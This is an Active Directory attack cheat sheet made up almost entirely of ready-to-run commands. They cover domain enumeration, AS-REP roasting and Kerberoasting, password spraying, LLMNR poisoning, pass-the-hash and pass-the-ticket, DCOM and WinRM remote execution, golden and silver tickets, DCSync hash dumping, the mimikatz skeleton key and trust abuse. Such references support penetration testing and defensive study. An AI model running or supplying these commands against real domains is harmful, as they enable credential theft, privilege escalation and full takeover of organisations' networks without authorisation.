# Active Directory Attacks Cheat Sheet

## Enumeration

### Domain Information

```powershell
# PowerView
Import-Module .\PowerView.ps1

# Domain info
Get-Domain
Get-DomainController
Get-DomainPolicy

# Forest info
Get-Forest
Get-ForestDomain

# Trusts
Get-DomainTrust
Get-ForestTrust

# AD Module
Import-Module ActiveDirectory
Get-ADDomain
Get-ADForest
```

### User Enumeration

```powershell
# PowerView
Get-DomainUser
Get-DomainUser -Identity admin
Get-DomainUser -SPN  # Kerberoastable
Get-DomainUser -AdminCount  # Admin accounts
Get-DomainUser -TrustedToAuth  # Constrained delegation

# Find specific users
Get-DomainUser -LDAPFilter "(description=*pass*)"
Get-DomainUser | Where-Object {$_.memberof -match "Domain Admins"}

# Enum with net
net user /domain
net user admin /domain
net group /domain
net group "Domain Admins" /domain
```

### Computer Enumeration

```powershell
# PowerView
Get-DomainComputer
Get-DomainComputer -Ping  # Only alive
Get-DomainComputer -OperatingSystem "*Server*"
Get-DomainComputer -Unconstrained  # Unconstrained delegation

# Find local admins
Find-LocalAdminAccess
Invoke-EnumerateLocalAdmin
```

### ACL Enumeration

```powershell
# Find interesting ACLs
Find-InterestingDomainAcl
Find-InterestingDomainAcl -ResolveGUIDs

# ACLs for specific user
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs

# ACLs where user has rights
Get-DomainObjectAcl -ResolveGUIDs | ? {$_.SecurityIdentifier -match "S-1-5-21-.*-1103"}
```

### BloodHound

```bash
# Collectors
# SharpHound (Windows)
.\SharpHound.exe -c All

# BloodHound.py (Linux)
bloodhound-python -u user -p 'password' -d domain.local -ns 10.10.10.10 -c All

# Import into BloodHound
# Start neo4j and BloodHound
# Drag and drop JSON/ZIP files
```

## Credential Attacks

### AS-REP Roasting

```bash
# Find accounts (no preauth required)
Get-DomainUser -PreauthNotRequired

# Linux - impacket
GetNPUsers.py domain.local/ -usersfile users.txt -format hashcat -outputfile asrep.txt

# Windows
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# Crack
hashcat -m 18200 asrep.txt wordlist.txt
```

### Kerberoasting

```bash
# Linux - impacket
GetUserSPNs.py domain.local/user:password -outputfile kerberoast.txt

# Windows - Rubeus
.\Rubeus.exe kerberoast /outfile:kerberoast.txt

# Windows - PowerView
Invoke-Kerberoast -OutputFormat Hashcat | fl

# Crack
hashcat -m 13100 kerberoast.txt wordlist.txt
```

### Password Spraying

```bash
# crackmapexec
crackmapexec smb 10.10.10.0/24 -u users.txt -p 'Password123' --continue-on-success

# kerbrute
kerbrute passwordspray -d domain.local users.txt 'Password123'

# Spray using Rubeus
.\Rubeus.exe brute /password:Password123 /noticket
```

### LLMNR/NBT-NS Poisoning

```bash
# Responder
responder -I eth0 -wrf

# Crack captured hashes
hashcat -m 5600 ntlmv2.txt wordlist.txt
```

## Lateral Movement

### Pass-the-Hash

```bash
# impacket
psexec.py -hashes :ntlmhash domain/user@10.10.10.10
wmiexec.py -hashes :ntlmhash domain/user@10.10.10.10
smbexec.py -hashes :ntlmhash domain/user@10.10.10.10

# crackmapexec
crackmapexec smb 10.10.10.10 -u user -H ntlmhash
crackmapexec smb 10.10.10.10 -u user -H ntlmhash -x "whoami"

# mimikatz
sekurlsa::pth /user:admin /domain:domain.local /ntlm:hash /run:cmd.exe
```

### Pass-the-Ticket

```powershell
# Export tickets
mimikatz # sekurlsa::tickets /export

# Import ticket
mimikatz # kerberos::ptt ticket.kirbi

# Rubeus
.\Rubeus.exe ptt /ticket:base64ticket
```

### Overpass-the-Hash

```powershell
# Request TGT with hash
mimikatz # sekurlsa::pth /user:admin /domain:domain.local /ntlm:hash /run:powershell.exe

# Rubeus
.\Rubeus.exe asktgt /user:admin /rc4:hash /ptt
```

### DCOM

```powershell
# PowerShell
$com = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","10.10.10.10"))
$com.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c calc.exe","7")

# impacket
dcomexec.py domain/user:password@10.10.10.10
```

### WinRM

```powershell
# PowerShell
Enter-PSSession -ComputerName dc01 -Credential domain\admin
Invoke-Command -ComputerName dc01 -ScriptBlock {whoami} -Credential domain\admin

# evil-winrm
evil-winrm -i 10.10.10.10 -u admin -p password
evil-winrm -i 10.10.10.10 -u admin -H ntlmhash
```

## Persistence

### Golden Ticket

```powershell
# Get krbtgt hash (need DC access)
mimikatz # lsadump::dcsync /user:krbtgt

# Create golden ticket
mimikatz # kerberos::golden /user:fakeadmin /domain:domain.local /sid:S-1-5-21-... /krbtgt:hash /ptt

# impacket
ticketer.py -nthash krbtgthash -domain-sid S-1-5-21-... -domain domain.local fakeadmin
export KRB5CCNAME=fakeadmin.ccache
psexec.py -k -no-pass domain.local/fakeadmin@dc01
```

### Silver Ticket

```powershell
# Create silver ticket (service-specific)
mimikatz # kerberos::golden /user:admin /domain:domain.local /sid:S-1-5-21-... /target:server.domain.local /service:cifs /rc4:servicehash /ptt
```

### DCSync

```bash
# mimikatz
lsadump::dcsync /user:domain\krbtgt
lsadump::dcsync /user:domain\Administrator

# impacket
secretsdump.py domain/user:password@dc01 -just-dc-user Administrator
secretsdump.py domain/user:password@dc01  # All hashes
```

### Skeleton Key

```powershell
# Inject into LSASS (password: mimikatz)
mimikatz # misc::skeleton

# Now any user can auth with "mimikatz" password
```

## Trusts

### Parent-Child Trust

```powershell
# Get trust key
mimikatz # lsadump::trust /patch

# Create inter-realm TGT
mimikatz # kerberos::golden /user:Administrator /domain:child.domain.local /sid:S-1-5-21-child /sids:S-1-5-21-parent-519 /krbtgt:hash /ptt
```

### Forest Trust

```bash
# Enumerate
Get-DomainTrust
Get-ForestTrust

# Attack if SID filtering disabled
# Add Enterprise Admins SID to ticket
```

## Tools Reference

| Tool | Purpose |
|------|---------|
| BloodHound | AD visualization and attack paths |
| PowerView | AD enumeration |
| Rubeus | Kerberos attacks |
| Mimikatz | Credential extraction |
| Impacket | Remote attacks |
| CrackMapExec | Swiss army knife |
| Kerbrute | User enum & spraying |
| Responder | LLMNR/NBT-NS poisoning |

---

*Last updated: 2026-02-09*
